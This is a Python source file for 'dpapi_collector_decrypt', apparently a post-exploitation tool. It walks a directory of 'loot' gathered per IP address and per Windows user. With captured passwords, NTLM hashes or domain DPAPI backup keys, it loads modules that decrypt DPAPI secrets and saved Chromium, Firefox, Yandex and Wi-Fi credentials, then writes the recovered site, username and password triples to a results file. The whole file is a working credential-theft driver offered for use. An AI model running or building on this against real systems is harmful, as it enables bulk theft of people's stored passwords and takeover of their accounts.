#!/usr/bin/env python3
"""
dpapi_collector_decrypt: offline decryption of Windows DPAPI secrets and browser credentials.

Loads modules from ./modules and runs them against <loot>/<IP>/Users/<User>/.

Supported credential formats (creds file or target):
  user:password
  user:NTHASH

All output is printed to console and written to:
  - dpapi_collector_decrypt_log_<YYYYMMDD_HHMMSS>.txt    (full log, no colors)
  - dpapi_collector_decrypt_result_<YYYYMMDD_HHMMSS>.txt (found credentials only)
"""
import os
import sys
import glob
import json
import argparse
import importlib
import re
import shutil
import datetime
import threading
from concurrent.futures import ThreadPoolExecutor

COLOR_RESET = "\033[0m"
COLOR_ORANGE = "\033[38;5;208m"
COLOR_GREEN = "\033[92m"
COLOR_CYAN = "\033[96m"
COLOR_RED = "\033[91m"

LOG_FILE = None
RESULT_FILE = None

_log_fh = None
_result_fh = None

_io_lock = threading.RLock()
_tls = threading.local()


def _set_current(ip, user):
    _tls.ip = ip
    _tls.user = user


def _current():
    return getattr(_tls, 'ip', ''), getattr(_tls, 'user', '')


HEX32 = re.compile(r'^[0-9a-fA-F]{32}$')
HEX32_ANY = re.compile(r'[0-9a-fA-F]{32}')

# Legacy module names kept as aliases for the merged Chromium module.
MODULE_ALIASES = {
    'chrome': 'chromium',
    'edge': 'chromium',
    'opera': 'chromium',
    'operagx': 'chromium',
}


def _write_log(msg):
    global _log_fh
    with _io_lock:
        if _log_fh:
            _log_fh.write(msg + "\n")
            _log_fh.flush()


def _write_result(msg):
    global _result_fh
    with _io_lock:
        if _result_fh:
            _result_fh.write(msg + "\n")
            _result_fh.flush()


def highlight(text):
    return f"{COLOR_ORANGE}{text}{COLOR_RESET}"


def _prefix():
    ip, user = _current()
    if ip and user:
        return f"{COLOR_CYAN}[{ip}] [{user}]{COLOR_RESET} "
    return ""


def _prefix_log():
    ip, user = _current()
    if ip and user:
        return f"[{ip}] [{user}] "
    return ""


def _valid_login(value):
    """Windows account names: letters, digits, '-', '_' and '.'."""
    return bool(value) and all(
        ch.isalpha() or ch.isdigit() or ch in '-_.'
        for ch in value
    )


def parse_cred_line(line):
    """
    Parse a single credential line:
      user:password   (password may contain ':')
      user:NTHASH     (exactly one ':', 32 hex chars at the end)

    The first ':' splits the line: everything before it is the login,
    everything after it is the secret.
      - if the secret is exactly a 32-hex hash -> login:hash;
      - otherwise it is a password; any 32-hex run inside the password
        is rejected.
    Login may contain letters, digits, '-', '_' and '.'.
    Returns ((None, username), {'type': ..., 'secret': ...}) or None.
    """
    line = line.strip()
    if not line or line.startswith('#'):
        return None
    if ':' not in line:
        return None

    user_part, secret = line.split(':', 1)
    user_part = user_part.strip()
    secret = secret.strip()

    if not _valid_login(user_part):
        return None
    username = user_part.lower()

    if not secret:
        return None
    if HEX32.match(secret):
        return (None, username), {'type': 'hash', 'secret': secret.lower()}

    # Any 32-hex run inside the password is invalid: e.g. the old
    # user:LMHASH:NTHASH form or user:pass:NTHASH.
    if HEX32_ANY.search(secret):
        return None

    return (None, username), {'type': 'password', 'secret': secret}


def parse_creds_file(filepath):
    creds = {}
    errors = []
    with open(filepath, 'r', encoding='utf-8') as f:
        for line_num, line in enumerate(f, 1):
            stripped = line.strip()
            if not stripped or stripped.startswith('#'):
                continue
            parsed = parse_cred_line(stripped)
            if parsed:
                key, val = parsed
                creds[key] = val
            else:
                errors.append(f"[!] {filepath}:{line_num}: invalid line — {stripped}")
    return creds, errors


def _user_matches(folder_name, cred_users):
    fn = folder_name.lower()
    for cu in cred_users:
        if fn == cu:
            return True
        if fn.startswith(cu + "."):
            return True
    return False


def _has_firefox_login_data(user_dir):
    """Return True only when a Firefox profile actually has saved logins."""
    profiles_dir = os.path.join(
        user_dir, 'AppData', 'Roaming', 'Mozilla', 'Firefox', 'Profiles'
    )
    if not os.path.isdir(profiles_dir):
        return False
    for profile in glob.glob(os.path.join(profiles_dir, '*')):
        if not os.path.isdir(profile):
            continue
        for name in ('logins.json', 'signons.sqlite'):
            path = os.path.join(profile, name)
            try:
                if not os.path.isfile(path) or os.path.getsize(path) == 0:
                    continue
                if name == 'logins.json':
                    try:
                        with open(path, 'r', encoding='utf-8') as fh:
                            data = json.load(fh)
                    except Exception:
                        # Non-empty but unreadable: assume it may contain logins.
                        return True
                    if data.get('logins'):
                        return True
                    continue
                return True
            except OSError:
                continue
    return False


def get_creds_for_user(creds, user):
    """Return credentials that belong to this profile folder.

    Credential keys are (None, username) — IP-specific credentials are not
    supported. A folder such as 'jsmith.corp' matches the credential 'jsmith';
    substring matches (e.g. 'admin' -> 'administrator') are not used.
    """
    user_lower = user.lower()
    results = []
    for (_ip, u_key), c in creds.items():
        if u_key == user_lower or user_lower.startswith(u_key + "."):
            results.append(c)
    return results


def find_backup_keys(loot_dir):
    found = []
    found.extend(glob.glob(os.path.join(loot_dir, '**', '*.pvk'), recursive=True))
    found.extend(glob.glob(os.path.join(loot_dir, '**', 'G$BCKUPKEY_*'), recursive=True))
    return [f for f in set(found) if not os.path.basename(f).startswith('BK-')]


def load_modules(modules_dir, module_names=None):
    parent = os.path.dirname(modules_dir)
    if parent not in sys.path:
        sys.path.insert(0, parent)

    if module_names:
        module_names = {MODULE_ALIASES.get(n, n) for n in module_names}

    modules = []
    for path in sorted(glob.glob(os.path.join(modules_dir, '*.py'))):
        fname = os.path.basename(path)
        if fname in ('__init__.py', 'base.py'):
            continue
        mod_name = fname[:-3]
        if module_names and mod_name not in module_names:
            continue
        try:
            mod = importlib.import_module(f"modules.{mod_name}")
        except Exception as e:
            print(f"[!] Failed to load module {mod_name}: {e}")
            continue
        modules.append(mod)
    return modules


def check_dependencies():
    missing = []

    # impacket-dpapi (CLI)
    if not shutil.which('impacket-dpapi'):
        missing.append("impacket (impacket-dpapi in PATH): pip install impacket")

    # python-registry (v20 / Wi-Fi keyMaterial)
    try:
        import Registry  # noqa: F401
    except ImportError:
        missing.append("python-registry: pip install python-registry")

    # dploot (Yandex)
    try:
        import dploot  # noqa: F401
    except ImportError:
        missing.append("dploot: pip install dploot")

    # pycryptodomex (Cryptodome)
    try:
        from Cryptodome.Cipher import AES  # noqa: F401
    except ImportError:
        missing.append("pycryptodomex: pip install pycryptodomex")

    # cryptography
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM  # noqa: F401
    except ImportError:
        missing.append("cryptography: pip install cryptography")

    # pyasn1 (Firefox key*.db)
    try:
        from pyasn1.codec.der import decoder  # noqa: F401
    except ImportError:
        missing.append("pyasn1: pip install pyasn1")

    if missing:
        print("[!] Missing required dependencies:")
        for m in missing:
            print(f"    - {m}")
        print("")
        print("[!] Install them and re-run. Example:")
        print("    python3 -m pip install impacket python-registry dploot pycryptodomex cryptography pyasn1")
        sys.exit(1)

def main():
    global _log_fh, _result_fh, LOG_FILE, RESULT_FILE

    parser = argparse.ArgumentParser(
        prog='dpapi_collector_decrypt',
        description='DPAPI Collector Decryptor (password or NTLM hash)'
    )
    parser.add_argument('target', nargs='?',
                        help='User:Password | User:NTHASH')
    parser.add_argument('-loot', default='./collected', help='Collected data directory')
    parser.add_argument('-creds', help='Credentials file')
    parser.add_argument('-modules', help='Comma-separated module list (default: all)')
    parser.add_argument('-master-password', default='', help='Firefox master password')
    parser.add_argument('--debug', action='store_true',
                        help='Print raw impacket/dploot output (MASTERKEYFILE, CREDENTIAL, ERROR, ...)')
    parser.add_argument('-j', '--jobs', type=int, default=min(4, os.cpu_count() or 1),
                        help='Parallel worker threads (default: min(4, CPU count); 1 = sequential)')
    args = parser.parse_args()

    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    LOG_FILE = f"dpapi_collector_decrypt_log_{ts}.txt"
    RESULT_FILE = f"dpapi_collector_decrypt_result_{ts}.txt"

    check_dependencies()

    project_root = os.path.dirname(os.path.abspath(__file__))
    if project_root not in sys.path:
        sys.path.insert(0, project_root)

    modules_dir = os.path.join(project_root, 'modules')
    if not os.path.isdir(modules_dir):
        print(f"[!] Modules directory not found: {modules_dir}")
        sys.exit(1)

    _log_fh = open(LOG_FILE, "w", encoding="utf-8")
    _result_fh = open(RESULT_FILE, "w", encoding="utf-8")

    def log_info(msg):
        with _io_lock:
            print(f"{_prefix()}{msg}")
            _write_log(f"{_prefix_log()}{msg}")

    def log_success(msg):
        with _io_lock:
            print(f"{_prefix()}{COLOR_GREEN}{msg}{COLOR_RESET}")
            _write_log(f"{_prefix_log()}{msg}")

    def log_warn(msg):
        with _io_lock:
            print(f"{_prefix()}{msg}")
            _write_log(f"{_prefix_log()}{msg}")

    def log_fail(msg):
        with _io_lock:
            print(f"{_prefix()}{COLOR_RED}{msg}{COLOR_RESET}")
            _write_log(f"{_prefix_log()}{msg}")

    context = {
        'info': log_info,
        'success': log_success,
        'warn': log_warn,
        'fail': log_fail,
    }

    # --- creds file ---
    creds = {}
    if args.creds and os.path.isfile(args.creds):
        parsed_creds, errors = parse_creds_file(args.creds)
        creds.update(parsed_creds)
        if errors:
            for err in errors:
                print(f"{COLOR_RED}{err}{COLOR_RESET}")
                _write_log(err)
            print(f"{COLOR_RED}[!] Fix the invalid lines above before running.{COLOR_RESET}")
            _write_log("[!] Fix the invalid lines above before running.")
            print(f"{COLOR_RED}    Allowed formats:{COLOR_RESET}")
            print(f"{COLOR_RED}      user:password{COLOR_RESET}")
            print(f"{COLOR_RED}      user:NTHASH{COLOR_RESET}")
            print(f"{COLOR_RED}    Login may contain letters, digits, '-', '_' and '.'.{COLOR_RESET}")
            print(f"{COLOR_RED}    A hash inside the password is not allowed.{COLOR_RESET}")
            _log_fh.close()
            _result_fh.close()
            sys.exit(1)

    # --- target ---
    if args.target:
        parsed = parse_cred_line(args.target)
        if parsed:
            key, val = parsed
            creds[key] = val
        else:
            log_fail(f"Could not parse target: {args.target}")
            _log_fh.close()
            _result_fh.close()
            return

    if not creds:
        log_fail("No credentials provided.")
        _log_fh.close()
        _result_fh.close()
        return

    backup_keys = find_backup_keys(args.loot)

    module_names = (
        [n.strip().lower() for n in args.modules.split(',') if n.strip()]
        if args.modules else None
    )
    modules = load_modules(modules_dir, module_names)
    if not modules:
        log_fail("No modules loaded.")
        _log_fh.close()
        _result_fh.close()
        return
    log_info(f"Loaded modules: {len(modules)} ({', '.join(m.Module.name for m in modules)})")

    cred_users = {u for (_, u) in creds.keys()}

    tasks = []
    for ip_dir in sorted(glob.glob(os.path.join(args.loot, '*'))):
        if not os.path.isdir(ip_dir):
            continue
        ip = os.path.basename(ip_dir)

        users_dir = os.path.join(ip_dir, 'Users')
        if not os.path.isdir(users_dir):
            _set_current(ip, "")
            log_info(f"No Users/ directory in {ip}")
            continue

        for user_dir in sorted(glob.glob(os.path.join(users_dir, '*'))):
            user = os.path.basename(user_dir)
            if not os.path.isdir(user_dir):
                continue

            _set_current(ip, user)

            if not _user_matches(user, cred_users):
                log_info("Skipping (does not match any cred user)")
                continue

            user_creds = get_creds_for_user(creds, user)
            for mod in modules:
                tasks.append((ip, user, user_dir, user_creds, mod))

    _set_current("", "")

    def _run_task(ip, user, user_dir, user_creds, mod):
        _set_current(ip, user)
        mod_name = getattr(getattr(mod, 'Module', None), 'name', mod.__name__)
        try:
            if mod_name == 'firefox':
                has_hash = any(c['type'] == 'hash' for c in user_creds)
                has_password = any(c['type'] == 'password' for c in user_creds)
                if (has_hash and not has_password and not args.master_password
                        and _has_firefox_login_data(user_dir)):
                    log_warn(
                        "firefox: NTLM hash is not supported for Firefox (key4.db). "
                        "Use the password or -master-password."
                    )
            instance = mod.Module(
                context, list(user_creds), backup_keys,
                args.loot, args.debug, args.master_password
            )
            results = instance.process(ip, user, user_dir)
            if results:
                for row in results:
                    if len(row) == 4:
                        browser, target, username, password = row
                    else:
                        target, username, password = row
                        browser = instance.name
                    with _io_lock:
                        print(f"{_prefix()}  {browser}: {highlight(f'{target} | {username} | {password}')}")
                        _write_result(f"[{ip}] [{user}] [{browser}] {target} | {username} | {password}")
                        _write_log(f"{_prefix_log()}  {browser}: {target} | {username} | {password}")
        except Exception as e:
            log_fail(f"{mod.__name__}: error: {e!r}")
        finally:
            _set_current("", "")

    jobs = max(1, args.jobs)
    if tasks:
        log_info(f"Tasks: {len(tasks)}, jobs: {jobs}")
        if jobs == 1:
            for task in tasks:
                _run_task(*task)
        else:
            with ThreadPoolExecutor(max_workers=jobs) as executor:
                futures = [executor.submit(_run_task, *task) for task in tasks]
                for future in futures:
                    future.result()

    _log_fh.close()
    _result_fh.close()
    print(f"\n{COLOR_GREEN}Log written to: {LOG_FILE}{COLOR_RESET}")
    print(f"{COLOR_GREEN}Results written to: {RESULT_FILE}{COLOR_RESET}")


if __name__ == '__main__':
    main()
